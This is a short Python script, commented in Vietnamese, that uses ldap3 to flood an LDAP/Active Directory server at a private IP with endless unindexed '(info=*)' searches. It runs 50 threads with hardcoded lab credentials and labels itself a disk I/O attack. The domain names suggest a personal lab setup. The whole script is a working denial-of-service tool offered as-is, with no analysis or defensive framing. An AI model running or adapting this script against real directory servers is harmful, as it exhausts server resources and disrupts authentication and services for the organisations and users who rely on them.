import ldap3
import time
from concurrent.futures import ThreadPoolExecutor

# --- CẤU HÌNH ---
TARGET_HOST = '192.168.100.10'
LDAP_USER = 'LVD1@levanduy074.it'
LDAP_PASS = '1'
BASE_DN = 'DC=levanduy074,DC=it'
NUM_THREADS = 50

# Payload: Tìm tất cả đối tượng có thuộc tính 'info' (thường không được index)
# Máy chủ phải lôi từng user ra để kiểm tra xem họ có 'info' không.
MALICIOUS_FILTER = "(info=*)" 

def stress_disk_io(thread_id):
    print(f"[Thread {thread_id}] Bắt đầu gửi truy vấn Unindexed...")
    while True:
        try:
            server = ldap3.Server(TARGET_HOST, port=389, get_info=ldap3.NONE)
            conn = ldap3.Connection(server, user=LDAP_USER, password=LDAP_PASS, auto_bind=True)
            
            # Gửi liên tục
            while True:
                conn.search(BASE_DN, MALICIOUS_FILTER, attributes=['dn'])
                
        except Exception:
            time.sleep(1)

def main():
    print(f"Tấn công Disk I/O vào {TARGET_HOST}...")
    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        for i in range(NUM_THREADS):
            executor.submit(stress_disk_io, i)

if __name__ == "__main__":
    main()
